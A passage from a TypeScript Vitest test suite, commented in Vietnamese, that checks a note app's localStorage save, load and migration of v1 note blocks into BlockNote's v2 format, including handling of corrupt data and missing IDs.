import { readFileSync } from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { BlockNoteEditor, defaultBlockSpecs } from '@blocknote/core';
// Parser TS thật, chỉ dùng cho gate "cotModel.ts giữ 0 phụ thuộc" ở cuối file.
import * as ts from 'typescript';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { createPage } from '../models/factory';
import type { Block } from '../models/types';
import { parseCauHinhCot } from '../blocknote/cot/cotModel';
import {
  parseSeoBai, kiemTraSeoBai, TRAN_SEO_TITLE, TRAN_SEO_MANG, TRAN_GHI_CHU_PHAT_HANH,
} from '../collab/baiBlog';
import { TRAN_TOM_TAT } from '../collab/tomTat';
// File TEST được phép import schema đầy đủ của app (kéo theo React/mermaid/chart.js);
// `storage.ts` thì KHÔNG — nó là tầng persistence, không được phụ thuộc tầng UI.
import { schema } from '../blocknote/schema';
import {
  CURRENT_VERSION,
  DEFAULT_BLOCK_TYPES,
  STORAGE_BACKUP_KEY,
  STORAGE_KEY,
  clearCorruptBackup,
  createDefaultState,
  hasCorruptBackup,
  isKnownV2BlockType,
  loadState,
  migrate,
  migrateBlockV1ToV2,
  normalizeImportedBlocks,
  parseImportedState,
  readCorruptBackup,
  saveState,
} from './storage';

// Dựng một block ở SHAPE v1 (định dạng tự chế trước BlockNote). Chỉ còn đúng một
// call site: test `migrate` trên state `version: 0`, nơi block v1 mới là dữ liệu
// đúng ngữ nghĩa. Không có nhánh 'todo'/'heading' vì không còn ai dùng.
function legacyParagraphBlock() {
  return { id: crypto.randomUUID(), type: 'paragraph', text: '' };
}

beforeEach(() => {
  localStorage.clear();
});

afterEach(() => {
  vi.unstubAllGlobals();
});

// Props mặc định của một block text BlockNote — dùng để dựng block v2 THẬT trong test.
const V2_TEXT_PROPS = {
  backgroundColor: 'default',
  textColor: 'default',
  textAlignment: 'left',
} as const;

/**
 * Ép một object literal về `Block`. Cần vì `Block` là union rất rộng của BlockNote:
 * literal viết tay có `type` bị widen thành `string` nên không tự khớp union.
 * CHỈ dùng cho dữ liệu test đã dựng đúng shape v2.
 */
function asBlock(block: Record<string, unknown>): Block {
  return block as unknown as Block;
}

describe('saveState / loadState roundtrip', () => {
  // State ở đây mang `version: CURRENT_VERSION` (=2) nên blocks BẮT BUỘC phải ở
  // định dạng BlockNote v2 (nhét block SHAPE v1 vào state gắn version 2 là ngữ
  // nghĩa mâu thuẫn). Test kiểm: pages/blocks/thứ tự phải nguyên vẹn qua save → load.
  it('giữ nguyên pages, blocks và thứ tự sau khi save rồi load', () => {
    const page1 = createPage('Trang 1');
    page1.blocks.push(
      asBlock({
        id: 'rt-p',
        type: 'paragraph',
        props: { ...V2_TEXT_PROPS },
        content: [{ type: 'text', text: 'Đoạn văn', styles: {} }],
        children: [],
      }),
      asBlock({
        id: 'rt-c',
        type: 'checkListItem',
        props: { ...V2_TEXT_PROPS, checked: false },
        content: [{ type: 'text', text: 'Việc cần làm', styles: {} }],
        children: [],
      }),
    );
    const page2 = createPage('Trang 2');
    page2.blocks.push(
      asBlock({
        id: 'rt-h',
        type: 'heading',
        props: { ...V2_TEXT_PROPS, level: 1 },
        content: [{ type: 'text', text: 'Tiêu đề', styles: {} }],
        children: [],
      }),
    );

    const state = {
      version: CURRENT_VERSION,
      pages: [page1, page2],
      activePageId: page1.id,
    };

    saveState(state);
    const loaded = loadState();

    expect(loaded).toEqual(state);
  });

  it('ghi version field vào dữ liệu đã lưu trong localStorage', () => {
    const state = createDefaultState();
    saveState(state);

    const raw = localStorage.getItem(STORAGE_KEY);
    expect(raw).not.toBeNull();
    const parsed = JSON.parse(raw as string);
    expect(parsed.version).toBe(CURRENT_VERSION);
  });
});

describe('loadState fallback', () => {
  it('trả về state mặc định hợp lệ khi localStorage rỗng', () => {
    const loaded = loadState();
    expect(loaded).toEqual(createDefaultState());
  });

  it('trả về state mặc định, không throw, khi dữ liệu là JSON không hợp lệ', () => {
    localStorage.setItem(STORAGE_KEY, '{ not valid json');
    expect(() => loadState()).not.toThrow();
    expect(loadState()).toEqual(createDefaultState());
  });

  it('trả về state mặc định, không throw, khi dữ liệu thiếu field bắt buộc', () => {
    localStorage.setItem(STORAGE_KEY, JSON.stringify({ version: CURRENT_VERSION }));
    expect(() => loadState()).not.toThrow();
    expect(loadState()).toEqual(createDefaultState());
  });

  it('trả về state mặc định, không throw, khi pages không phải mảng', () => {
    localStorage.setItem(
      STORAGE_KEY,
      JSON.stringify({ version: CURRENT_VERSION, pages: 'oops', activePageId: null }),
    );
    expect(() => loadState()).not.toThrow();
    expect(loadState()).toEqual(createDefaultState());
  });

  it('trả về state mặc định, không throw, khi dữ liệu lưu là null literal', () => {
    localStorage.setItem(STORAGE_KEY, 'null');
    expect(() => loadState()).not.toThrow();
    expect(loadState()).toEqual(createDefaultState());
  });
});

describe('migrate', () => {
  // Từ v2, migrate có nhiệm vụ map block v1 → block BlockNote, nên không so sánh
  // `toEqual([page])` cả mảng page (kể cả blocks). Test kiểm: "version được nâng,
  // pages và activePageId không bị mất/đảo" — số lượng page, title và activePageId;
  // assertion về blocks khớp semantics map.
  it('nâng cấp dữ liệu từ version cũ hơn lên đúng version hiện tại, giữ nguyên pages/activePageId', () => {
    const page = createPage('Trang cũ');
    page.blocks.push(legacyParagraphBlock() as unknown as (typeof page.blocks)[number]);
    const oldData = { version: 0, pages: [page], activePageId: page.id };

    const migrated = migrate(oldData, 0);

    expect(migrated.version).toBe(CURRENT_VERSION);
    expect(migrated.pages).toHaveLength(1);
    expect(migrated.pages[0].id).toBe(page.id);
    expect(migrated.pages[0].title).toBe('Trang cũ');
    // 2 block: 1 paragraph rỗng do `createPage()` tự seed + 1 block v1 đẩy thêm vào.
    expect(migrated.pages[0].blocks).toHaveLength(2);
    expect(migrated.activePageId).toBe(page.id);
  });

  it('dữ liệu version cũ thiếu field bắt buộc được điền giá trị mặc định hợp lệ', () => {
    const migrated = migrate({ version: 0 }, 0);

    expect(migrated).toEqual(createDefaultState());
  });

  it('dữ liệu đã đúng version hiện tại đi qua migrate không bị thay đổi (pass-through)', () => {
    const page = createPage('Trang hiện tại');
    const state = { version: CURRENT_VERSION, pages: [page], activePageId: page.id };

    const migrated = migrate(state, CURRENT_VERSION);

    expect(migrated).toBe(state);
  });
});

describe('CURRENT_VERSION', () => {
  it('đã được nâng lên 2 (định dạng block BlockNote)', () => {
    expect(CURRENT_VERSION).toBe(2);
  });
});

describe('migrateBlockV1ToV2 — map 8 loại block v1 sang block BlockNote', () => {
  // Khoá TOÀN BỘ shape (không chỉ `type`/`content`): nếu ai đổi `DEFAULT_TEXT_PROPS`
  // — ví dụ `textAlignment` 'left' → 'right' — mọi nội dung của người dùng sẽ bị đổi
  // căn lề sau migration, và các assertion chỉ soi `type`/`content` sẽ không phát hiện.
  it('paragraph → paragraph với ĐẦY ĐỦ shape block BlockNote mặc định', () => {
    expect(migrateBlockV1ToV2({ id: 'b1', type: 'paragraph', text: 'Xin chào' })).toEqual({
      id: 'b1',
      type: 'paragraph',
      props: { backgroundColor: 'default', textColor: 'default', textAlignment: 'left' },
      content: [{ type: 'text', text: 'Xin chào', styles: {} }],
      children: [],
    });
  });

  // `quote` của BlockNote KHÔNG có prop `textAlignment` — khoá luôn để không ai
  // "dọn dẹp" bằng cách trải DEFAULT_TEXT_PROPS vào đây.
  it('quote → quote với ĐẦY ĐỦ shape (không có prop textAlignment)', () => {
    expect(migrateBlockV1ToV2({ id: 'q9', type: 'quote', text: 'Trích' })).toEqual({
      id: 'q9',
      type: 'quote',
      props: { backgroundColor: 'default', textColor: 'default' },
      content: [{ type: 'text', text: 'Trích', styles: {} }],
      children: [],
    });
  });

  it.each([1, 2, 3] as const)('heading level %i → heading với props.level tương ứng', (level) => {
    const result = migrateBlockV1ToV2({ id: 'h1', type: 'heading', level, text: 'Tiêu đề' });

    if (result.type !== 'heading') throw new Error(`kỳ vọng heading, nhận ${result.type}`);
    expect(result.props.level).toBe(level);
    expect(result.content).toEqual([{ type: 'text', text: 'Tiêu đề', styles: {} }]);
  });

  it.each([true, false])('todo checked=%s → checkListItem giữ đúng props.checked', (checked) => {
    const result = migrateBlockV1ToV2({ id: 't1', type: 'todo', text: 'Việc cần làm', checked });

    if (result.type !== 'checkListItem')
      throw new Error(`kỳ vọng checkListItem, nhận ${result.type}`);
    expect(result.props.checked).toBe(checked);
    expect(result.content).toEqual([{ type: 'text', text: 'Việc cần làm', styles: {} }]);
  });

  it('bulleted-list-item → bulletListItem', () => {
    const result = migrateBlockV1ToV2({
      id: 'l1',
      type: 'bulleted-list-item',
      text: 'Gạch đầu dòng',
    });

    expect(result.type).toBe('bulletListItem');
    expect(result.content).toEqual([{ type: 'text', text: 'Gạch đầu dòng', styles: {} }]);
  });

  it('divider → divider (block gốc của BlockNote, không có nội dung)', () => {
    const result = migrateBlockV1ToV2({ id: 'd1', type: 'divider' });

    expect(result.type).toBe('divider');
    expect(result.id).toBe('d1');
  });

  it('code → codeBlock, giữ nguyên code và props.language', () => {
    const result = migrateBlockV1ToV2({
      id: 'c1',
      type: 'code',
      code: 'const a = 1;',
      language: 'typescript',
    });

    if (result.type !== 'codeBlock') throw new Error(`kỳ vọng codeBlock, nhận ${result.type}`);
    expect(result.props.language).toBe('typescript');
    expect(result.content).toEqual([{ type: 'text', text: 'const a = 1;', styles: {} }]);
  });

  it('code thiếu language → codeBlock với language mặc định "text"', () => {
    const result = migrateBlockV1ToV2({ id: 'c2', type: 'code', code: 'echo hi' });

    if (result.type !== 'codeBlock') throw new Error(`kỳ vọng codeBlock, nhận ${result.type}`);
    expect(result.props.language).toBe('text');
  });

  it('markdown → paragraph giữ NGUYÊN VẸN text thô, kể cả ký tự xuống dòng', () => {
    const raw = '# Tiêu đề\n\n- mục 1\n- mục 2';
    const result = migrateBlockV1ToV2({ id: 'm1', type: 'markdown', text: raw });

    expect(result.type).toBe('paragraph');
    expect(result.content).toEqual([{ type: 'text', text: raw, styles: {} }]);
  });

  // Ý ĐỊNH gốc (giữ nguyên): block có shape không nhận diện được KHÔNG được làm hỏng
  // dữ liệu. KỲ VỌNG đã đổi 2 lần và đây là bản cuối:
  //   - `type` HỢP LỆ với BlockNote nhưng shape không phải v1 → trả nguyên block;
  //   - `type` KHÔNG hợp lệ với BlockNote → bọc vào paragraph mang JSON gốc, vì
  //     `BlockNoteEditor.create({ initialContent })` NÉM khi gặp type lạ, mà
  //     `Editor.tsx` gọi `useCreateBlockNote` ngay trong thân render và không có
  //     ErrorBoundary → màn hình trắng, reload vẫn trắng vì localStorage vẫn giữ
  //     dữ liệu xấu. Bọc lại thì người dùng vẫn đọc/copy được nội dung.
  it('block type hợp lệ với BlockNote nhưng thiếu field text được giữ nguyên, không bị đụng vào', () => {
    const v2Ish = { id: 'p9', type: 'paragraph' };

    // `toBe` chứ không phải `toEqual`: khẳng định ĐÚNG CÙNG reference đi qua, tức
    // hàm không hề dựng lại object — mạnh hơn "giống nhau về giá trị".
    expect(migrateBlockV1ToV2(v2Ish)).toBe(v2Ish);
  });

  // Block type hợp lệ nhưng THIẾU `id` không được
  // đi qua nguyên vẹn — nguồn nhập từ ngoài (markdown import qua
  // `normalizeImportedBlocks`) đưa vào block chưa từng qua editor nên chưa có id,
  // khác với ca "lành lặn" ở test ngay phía trên (đã có id, giữ nguyên reference).
  // Test này cột thẳng vào `migrateBlockV1ToV2` (đường dùng chung), không đi vòng
  // qua `normalizeImportedBlocks`.
  it('block type hợp lệ với BlockNote nhưng THIẾU id được cấp id mới', () => {
    const result = migrateBlockV1ToV2({ type: 'paragraph' });

    expect(typeof result.id).toBe('string');
    expect(result.id).not.toBe('');
  });

  it('block có type KHÔNG thuộc schema BlockNote được bọc vào paragraph mang JSON gốc', () => {
    const corrupt = { id: 'x1', type: 'khong-ton-tai', payload: 'giữ lại tôi' };

    const result = migrateBlockV1ToV2(corrupt);

    expect(result.type).toBe('paragraph');
    expect(result.id).toBe('x1');
    expect(result.content).toEqual([
      { type: 'text', text: JSON.stringify(corrupt), styles: {} },
    ]);
  });

  // Hành vi CHUẨN HOÁ thuần của migrate()/migrateBlockV1ToV2() — App không đọc
  // localStorage trực tiếp, nên chỗ đúng để kiểm là module test này.
  it('heading v1 có level ngoài miền 1|2|3 được ép về level hợp lệ', () => {
    const result = migrateBlockV1ToV2({ id: 'h1', type: 'heading', level: 7, text: 'Tiêu đề' });
    expect(result.type).toBe('heading');
    expect((result.props as { level: number }).level).toBe(1);
  });

  it('todo v1 có `checked` không phải boolean được ép về boolean', () => {
    const result = migrateBlockV1ToV2({ id: 't1', type: 'todo', text: 'Việc', checked: 'yes' as unknown as boolean });
    expect(result.type).toBe('checkListItem');
    expect((result.props as { checked: unknown }).checked).toBe(false);
  });

  it('block type lạ nằm trong `children` cũng được bọc lại (đệ quy)', () => {
    const page = migrate(
      {
        pages: [
          {
            id: 'p1',
            title: 'Trang',
            blocks: [
              {
                id: 'b1',
                type: 'paragraph',
                props: {},
                content: [],
                children: [{ id: 'b2', type: 'khong-ton-tai', props: {}, content: [], children: [] }],
              },
            ],
          },
        ],
        activePageId: null,
      },
      1,
    ).pages[0];
    const child = (page.blocks[0] as { children: Block[] }).children[0];
    expect(child.type).toBe('paragraph');
    expect(JSON.stringify(child)).toContain('khong-ton-tai');
  });

  it('mermaid/chart có `props.source` không phải string được ép về chuỗi JSON', () => {
    const result = migrateBlockV1ToV2({
      id: 'm1',
      type: 'mermaid',
      props: { source: { khong: 'phai string' } },
      children: [],
    } as unknown as Record<string, unknown>);
    expect(typeof (result.props as { source: unknown }).source).toBe('string');
    expect((result.props as { source: string }).source).toContain('khong');
  });
});

describe('loadState giữ nguyên version của dữ liệu do bản MỚI HƠN ghi ra (Math.max)', () => {
  it('version tương lai trên đĩa không bị hạ cấp khi loadState chuẩn hoá', () => {
    localStorage.setItem(
      STORAGE_KEY,
      JSON.stringify({
        version: CURRENT_VERSION + 1,
        pages: [{ id: 'p1', title: 'Từ bản tương lai', blocks: [] }],
        activePageId: 'p1',
      }),
    );
    const loaded = loadState();
    expect(loaded.version).toBe(CURRENT_VERSION + 1);
    expect(loaded.pages[0].title).toBe('Từ bản tương lai');
  });
});

describe('DEFAULT_BLOCK_TYPES liệt kê tay', () => {
  // `storage.ts` KHÔNG được import `defaultBlockSpecs` như một GIÁ TRỊ: nó nằm
  // trên đồ thị import tĩnh của entry, nên `Object.keys(defaultBlockSpecs)` kéo
  // trọn @blocknote/core + prosemirror vào đường tải đầu tiên (xem
  // bundleEntrySize.test.ts). Cái giá của việc liệt kê tay là nó có thể lệch
  // khỏi thư viện sau một lần nâng cấp — test này là chốt chặn cho đúng cái giá
  // đó. File test import thoải mái vì test không đi vào bundle.
  it('khớp Object.keys(defaultBlockSpecs) của thư viện', () => {
    expect([...DEFAULT_BLOCK_TYPES].sort()).toEqual(Object.keys(defaultBlockSpecs).sort());
  });
});

describe('isKnownV2BlockType', () => {
  // Test KHOÁ ĐỒNG BỘ: `storage.ts` không được import `src/blocknote/schema.ts`
  // (sẽ kéo React/mermaid/chart.js vào tầng persistence) nên nó tự dựng danh sách
  // type v2 từ `defaultBlockSpecs` + danh sách custom block khai tại chỗ. Test này
  // là chốt chặn: thêm custom block thứ 3 vào schema mà quên cập nhật storage.ts
  // thì test ĐỎ ngay, thay vì tới lúc chạy mới bị bọc nhầm thành paragraph.
  it('công nhận MỌI block type có trong schema thật của app', () => {
    const schemaTypes = Object.keys(schema.blockSchema);

    expect(schemaTypes.length).toBeGreaterThan(0);
    expect(schemaTypes.filter((type) => !isKnownV2BlockType(type))).toEqual([]);
  });

  // Chiều NGƯỢC LẠI của test trên, và nó bắt một lớp lỗi khác hẳn: nếu app thu hẹp
  // `blockSpecs` (bỏ bớt một block mặc định khỏi schema) thì `isKnownV2BlockType`
  // vẫn trả `true` cho type đó vì nó dựng danh sách từ `defaultBlockSpecs` của thư
  // viện, không phải từ schema thật. Khi ấy `passThroughV2Block` cho block đó đi
  // qua nguyên vẹn → `BlockNoteEditor.create` ném → màn hình trắng. Guard mất tác
  // dụng một cách im lặng, đúng thứ nó sinh ra để chặn.
  it('KHÔNG công nhận type nào nằm ngoài schema thật của app', () => {
    const schemaTypes = new Set(Object.keys(schema.blockSchema));

    // Quét đúng nguồn mà `isKnownV2BlockType` dựng danh sách từ đó: mọi type nó
    // công nhận đều phải có mặt trong schema thật.
    const recognizedOutsideSchema = [
      ...Object.keys(defaultBlockSpecs),
      'mermaid',
      'chart',
      'youtube',
      'dubtrack',
      'formQuestion',
      'formSummary',
      'quoteTable',
      'progressTable',
    ].filter((type) => isKnownV2BlockType(type) && !schemaTypes.has(type));

    expect(recognizedOutsideSchema).toEqual([]);
  });

  it('không công nhận type ngoài schema', () => {
    expect(isKnownV2BlockType('khong-ton-tai')).toBe(false);
  });
});

// ---------------------------------------------------------------------------
// Hồi quy: có giai đoạn app ĐÃ ghi block ở định dạng BlockNote nhưng
// state vẫn mang `version: 1` (CURRENT_VERSION chưa được bump). Sau khi bump
// lên 2, migrate không được phép "migrate lại" những block vốn đã là v2.
// ---------------------------------------------------------------------------
describe('migrate không phá block đã ở định dạng BlockNote dù version ghi là 1', () => {
  const v2Paragraph = {
    id: 'v2-p',
    type: 'paragraph',
    props: { ...V2_TEXT_PROPS },
    content: [{ type: 'text', text: 'Nội dung đã là v2', styles: {} }],
    children: [],
  };
  const v2Heading = {
    id: 'v2-h',
    type: 'heading',
    props: { ...V2_TEXT_PROPS, level: 2 },
    content: [{ type: 'text', text: 'Tiêu đề v2', styles: {} }],
    children: [],
  };
  const v2Mermaid = {
    id: 'v2-m',
    type: 'mermaid',
    props: { source: 'graph TD; A-->B;' },
    children: [],
  };
  const v2Divider = { id: 'v2-d', type: 'divider', props: {}, children: [] };

  function stateWithV2Blocks() {
    return {
      version: 1,
      pages: [
        {
          id: 'p1',
          title: 'Trang ghi trong cửa sổ F006–F015',
          blocks: [v2Paragraph, v2Heading, v2Mermaid, v2Divider],
        },
      ],
      activePageId: 'p1',
    };
  }

  it('giữ nguyên vẹn content, props.level và props.source qua migrate', () => {
    const migrated = migrate(stateWithV2Blocks(), 1);

    expect(migrated.version).toBe(CURRENT_VERSION);
    expect(migrated.pages[0].blocks).toEqual([v2Paragraph, v2Heading, v2Mermaid, v2Divider]);
  });

  it('giữ nguyên vẹn content và props.source qua loadState', () => {
    localStorage.setItem(STORAGE_KEY, JSON.stringify(stateWithV2Blocks()));

    const loaded = loadState();

    expect(loaded.version).toBe(CURRENT_VERSION);
    expect(loaded.pages[0].blocks).toEqual([v2Paragraph, v2Heading, v2Mermaid, v2Divider]);
  });

  it('vẫn migrate được block v1 nằm lẫn cùng block v2 trong một page', () => {
    const mixed = {
      version: 1,
      pages: [
        {
          id: 'p1',
          title: 'Hỗn hợp',
          blocks: [v2Mermaid, { id: 'old', type: 'todo', text: 'Việc cũ', checked: true }],
        },
      ],
      activePageId: 'p1',
    };

    const migrated = migrate(mixed, 1);

    expect(migrated.pages[0].blocks[0]).toEqual(v2Mermaid);
    expect(migrated.pages[0].blocks[1].type).toBe('checkListItem');
  });
});

// ---------------------------------------------------------------------------
// `loadState` KHÔNG được biến lỗi trong migration thành "state mặc định rỗng":
// `App.tsx` có `useEffect` gọi `saveState(...)` ngay sau mount, nên một state rỗng
// trả về từ loadState sẽ được GHI ĐÈ lên localStorage → mất sạch, im lặng, vĩnh viễn.
// ---------------------------------------------------------------------------
describe('loadState không được nuốt lỗi migration thành mất dữ liệu', () => {
  // CẢ HAI page đều thiếu id: nếu chỉ một page thiếu thì assertion "id khác nhau"
  // thực chất chỉ so với id có sẵn của page kia — luôn đúng, và nhánh fallback sinh
  // id hằng số sẽ lọt. `activePageId: null` vì không còn id nào để trỏ tới.
  function stateWithBrokenPage() {
    return {
      version: 1,
      pages: [
        { title: 'Trang thiếu id 1', blocks: [{ id: 'b1', type: 'paragraph', text: 'Giữ tôi' }] },
        { title: 'Trang thiếu id 2', blocks: [] },
      ],
      activePageId: null,
    };
  }

  it('vẫn migrate được khi crypto.randomUUID không khả dụng (non-secure context, mở app qua LAN)', () => {
    // `npm run dev -- --host` rồi mở qua http://192.168.x.x:5173 là non-secure
    // context → `crypto.randomUUID` là undefined. Mô phỏng đúng ca đó.
    vi.stubGlobal('crypto', {});
    localStorage.setItem(STORAGE_KEY, JSON.stringify(stateWithBrokenPage()));

    const loaded = loadState();

    expect(loaded.pages).toHaveLength(2);
    expect(loaded.pages[0].blocks[0].content).toEqual([
      { type: 'text', text: 'Giữ tôi', styles: {} },
    ]);
    expect(loaded.pages[0].id).not.toBe('');
    expect(loaded.pages[1].id).not.toBe('');
    // Id trùng nhau = React key đụng nhau + `activePage`/`handleDeletePage` tra theo
    // id trúng nhầm page. Đây chính là lý do nhánh fallback tồn tại.
    expect(loaded.pages[0].id).not.toBe(loaded.pages[1].id);
  });

  it('block type lạ trong page hỏng cũng nhận id fallback phân biệt', () => {
    vi.stubGlobal('crypto', {});
    localStorage.setItem(
      STORAGE_KEY,
      JSON.stringify({
        version: 1,
        pages: [
          {
            id: 'p1',
            title: 'Trang',
            blocks: [{ type: 'khong-ton-tai' }, { type: 'cung-khong-ton-tai' }],
          },
        ],
        activePageId: 'p1',
      }),
    );

    const [first, second] = loadState().pages[0].blocks;

    expect(first.id).not.toBe('');
    expect(second.id).not.toBe('');
    expect(first.id).not.toBe(second.id);
  });

  it('lỗi bất ngờ trong migration nổi lên thay vì bị nuốt thành state rỗng', () => {
    vi.stubGlobal('crypto', {
      randomUUID: () => {
        throw new Error('boom');
      },
    });
    localStorage.setItem(STORAGE_KEY, JSON.stringify(stateWithBrokenPage()));

    expect(() => loadState()).toThrow('boom');
  });
});

describe('migrate map block v1 bên trong từng page', () => {
  it('map mọi block trong page.blocks sang block BlockNote khi nâng version', () => {
    const oldData = {
      version: 1,
      pages: [
        {
          id: 'p1',
          title: 'Trang v1',
          blocks: [
            { id: 'b1', type: 'paragraph', text: 'A' },
            { id: 'b2', type: 'todo', text: 'B', checked: true },
            { id: 'b3', type: 'divider' },
            { id: 'b4', type: 'code', code: 'x', language: 'js' },
          ],
        },
      ],
      activePageId: 'p1',
    };

    const migrated = migrate(oldData, 1);

    expect(migrated.version).toBe(CURRENT_VERSION);
    expect(migrated.pages[0].title).toBe('Trang v1');
    expect(migrated.pages[0].blocks.map((block) => block.type)).toEqual([
      'paragraph',
      'checkListItem',
      'divider',
      'codeBlock',
    ]);
  });

  it('page hỏng thiếu id vẫn được giữ lại và nhận id mới, không trùng nhau', () => {
    const migrated = migrate(
      { version: 1, pages: [{ title: 'A' }, { title: 'B' }], activePageId: null },
      1,
    );

    expect(migrated.pages).toHaveLength(2);
    expect(migrated.pages[0].id).not.toBe('');
    expect(migrated.pages[0].id).not.toBe(migrated.pages[1].id);
  });
});

// ---------------------------------------------------------------------------
// Test migration RIÊNG trên một `AppState` version 1 HOÀN CHỈNH, đủ 8 loại
// block cũ nằm trong CÙNG một page, đi qua `migrate()` (không phải gọi
// `migrateBlockV1ToV2` lẻ). Đây là dữ liệu ghi chú thật trên máy người dùng: mất
// nội dung là hỏng không cứu được, nên fixture phải mang nội dung THẬT (có dấu,
// có `\n`, có markdown thô) chứ không phải chuỗi rỗng.
// ---------------------------------------------------------------------------
describe('migrate — AppState v1 thật đủ 8 loại block, không mất nội dung', () => {
  const V1_TEXT = {
    paragraph: 'Đoạn văn thường, có dấu tiếng Việt đầy đủ.',
    heading: 'Mục tiêu quý III',
    todo: 'Nộp báo cáo tài chính',
    bullet: 'Gạch đầu dòng thứ nhất',
    quote: 'Trích: giữ nguyên nội dung là bắt buộc',
    // WHITESPACE Ở BIÊN LÀ CÓ CHỦ Ý, KHÔNG PHẢI LỖI ĐỊNH DẠNG: code block thật của
    // người dùng gần như luôn có thụt đầu dòng và một newline cuối. Nếu mọi chuỗi
    // trong fixture đều "sạch biên" thì một mutation `text.trim()`/`.trimEnd()` trong
    // `inlineText` của storage.ts sẽ LỌT qua toàn bộ suite — tức describe này không
    // còn chặn được đúng loại mất nội dung mà nó sinh ra để chặn.
    code: "  const a = 1;\n  console.log('xin chào');\n",
    markdown: '# Ghi chú tuần\n\n- Mua sữa\n- Gọi mẹ\n\nĐoạn kết.',
  } as const;

  /** Fixture `AppState` version 1 — đủ 8 loại block cũ trong một page. */
  function fixtureV1() {
    return {
      version: 1,
      pages: [
        {
          id: 'trang-that',
          title: 'Ghi chú thật của người dùng',
          blocks: [
            { id: 'b1', type: 'paragraph', text: V1_TEXT.paragraph },
            { id: 'b2', type: 'heading', level: 2, text: V1_TEXT.heading },
            { id: 'b3', type: 'todo', text: V1_TEXT.todo, checked: true },
            { id: 'b4', type: 'bulleted-list-item', text: V1_TEXT.bullet },
            { id: 'b5', type: 'quote', text: V1_TEXT.quote },
            { id: 'b6', type: 'divider' },
            { id: 'b7', type: 'code', code: V1_TEXT.code, language: 'typescript' },
            { id: 'b8', type: 'markdown', text: V1_TEXT.markdown },
          ],
        },
      ],
      activePageId: 'trang-that',
    };
  }

  /** Toàn bộ shape kỳ vọng sau migrate, theo đúng thứ tự của fixture. */
  const EXPECTED_V2_BLOCKS = [
    {
      id: 'b1',
      type: 'paragraph',
      props: { ...V2_TEXT_PROPS },
      content: [{ type: 'text', text: V1_TEXT.paragraph, styles: {} }],
      children: [],
    },
    {
      id: 'b2',
      type: 'heading',
      props: { ...V2_TEXT_PROPS, level: 2 },
      content: [{ type: 'text', text: V1_TEXT.heading, styles: {} }],
      children: [],
    },
    {
      id: 'b3',
      type: 'checkListItem',
      props: { ...V2_TEXT_PROPS, checked: true },
      content: [{ type: 'text', text: V1_TEXT.todo, styles: {} }],
      children: [],
    },
    {
      id: 'b4',
      type: 'bulletListItem',
      props: { ...V2_TEXT_PROPS },
      content: [{ type: 'text', text: V1_TEXT.bullet, styles: {} }],
      children: [],
    },
    // `quote` KHÔNG có prop `textAlignment` — khoá luôn tại đây.
    {
      id: 'b5',
      type: 'quote',
      props: { backgroundColor: 'default', textColor: 'default' },
      content: [{ type: 'text', text: V1_TEXT.quote, styles: {} }],
      children: [],
    },
    { id: 'b6', type: 'divider', props: {}, content: undefined, children: [] },
    {
      id: 'b7',
      type: 'codeBlock',
      props: { language: 'typescript' },
      content: [{ type: 'text', text: V1_TEXT.code, styles: {} }],
      children: [],
    },
    // `markdown` → paragraph giữ NGUYÊN VĂN text thô (migrate là hàm sync,
    // không parse markdown). Không mất một ký tự nào.
    {
      id: 'b8',
      type: 'paragraph',
      props: { ...V2_TEXT_PROPS },
      content: [{ type: 'text', text: V1_TEXT.markdown, styles: {} }],
      children: [],
    },
  ];

  /** Ghép toàn bộ text hiển thị của một block về một chuỗi (block không có nội dung → ''). */
  function plainText(block: Block): string {
    const content = (block as { content?: unknown }).content;
    if (!Array.isArray(content)) return '';
    return content
      .map((node) =>
        typeof node === 'object' && node !== null && 'text' in node
          ? String((node as { text: unknown }).text)
          : '',
      )
      .join('');
  }

  // Assertion trực tiếp cho "fixture là AppState v1 đủ 8 loại block cũ".
  //
  // TRUNG THỰC VỀ VAI TRÒ: test này KHÔNG gọi hàm nào của `storage.ts`, nên nó không
  // kiểm chứng production code và không thể đỏ vì một bug trong migrate.
  //
  // Giá trị của nó KHÔNG phải "test khác sẽ xanh nếu fixture bị rút gọn" — đã ĐO và điều
  // đó SAI: bỏ một loại block khỏi fixture làm 7 test đỏ, đổi `checked` về false hoặc bỏ
  // `language` làm 4 test đỏ. Giá trị là ĐỌC ĐƯỢC: nó phát biểu thẳng hợp đồng
  // ("fixture đúng là v1, đủ 8 loại, có todo checked + code có language") ở một chỗ, để
  // khi fixture bị sửa thì nguyên nhân hiện ra ngay ở tên test này thay vì bắt người đọc
  // dò trong diff 8 object của các test kia.
  it('[fixture guard] fixture là AppState version 1 với đủ 8 loại block cũ, nội dung thật', () => {
    const fixture = fixtureV1();

    expect(fixture.version).toBe(1);
    expect(fixture.pages[0].blocks.map((block) => block.type)).toEqual([
      'paragraph',
      'heading',
      'todo',
      'bulleted-list-item',
      'quote',
      'divider',
      'code',
      'markdown',
    ]);
    expect(fixture.pages[0].blocks).toContainEqual({
      id: 'b3',
      type: 'todo',
      text: V1_TEXT.todo,
      checked: true,
    });
    expect(fixture.pages[0].blocks).toContainEqual({
      id: 'b7',
      type: 'code',
      code: V1_TEXT.code,
      language: 'typescript',
    });
  });

  // Version + metadata của page.
  it('migrate(fixtureV1, 1) trả version 2 và giữ nguyên page/activePageId', () => {
    const migrated = migrate(fixtureV1(), 1);

    expect(migrated.version).toBe(CURRENT_VERSION);
    expect(migrated.pages).toHaveLength(1);
    expect(migrated.pages[0].id).toBe('trang-that');
    expect(migrated.pages[0].title).toBe('Ghi chú thật của người dùng');
    expect(migrated.activePageId).toBe('trang-that');
    expect(migrated.pages[0].blocks).toHaveLength(8);
  });

  // Mỗi block map đúng type mới, ĐÚNG THỨ TỰ (không block nào bị nuốt/đảo).
  // Cố ý TÁCH RIÊNG dù `khoá đầy đủ shape` bên dưới bao trùm: khi map sai type hoặc
  // đảo/nuốt thứ tự, test này in ra thẳng hai mảng type/id lệch nhau ở đâu, thay vì
  // bắt người đọc dò trong diff của 8 object đầy đủ props/content/children.
  it('mỗi block v1 map sang đúng type BlockNote, giữ nguyên thứ tự', () => {
    const migrated = migrate(fixtureV1(), 1);

    expect(migrated.pages[0].blocks.map((block) => block.type)).toEqual([
      'paragraph',
      'heading',
      'checkListItem',
      'bulletListItem',
      'quote',
      'divider',
      'codeBlock',
      'paragraph',
    ]);
    expect(migrated.pages[0].blocks.map((block) => block.id)).toEqual([
      'b1',
      'b2',
      'b3',
      'b4',
      'b5',
      'b6',
      'b7',
      'b8',
    ]);
  });

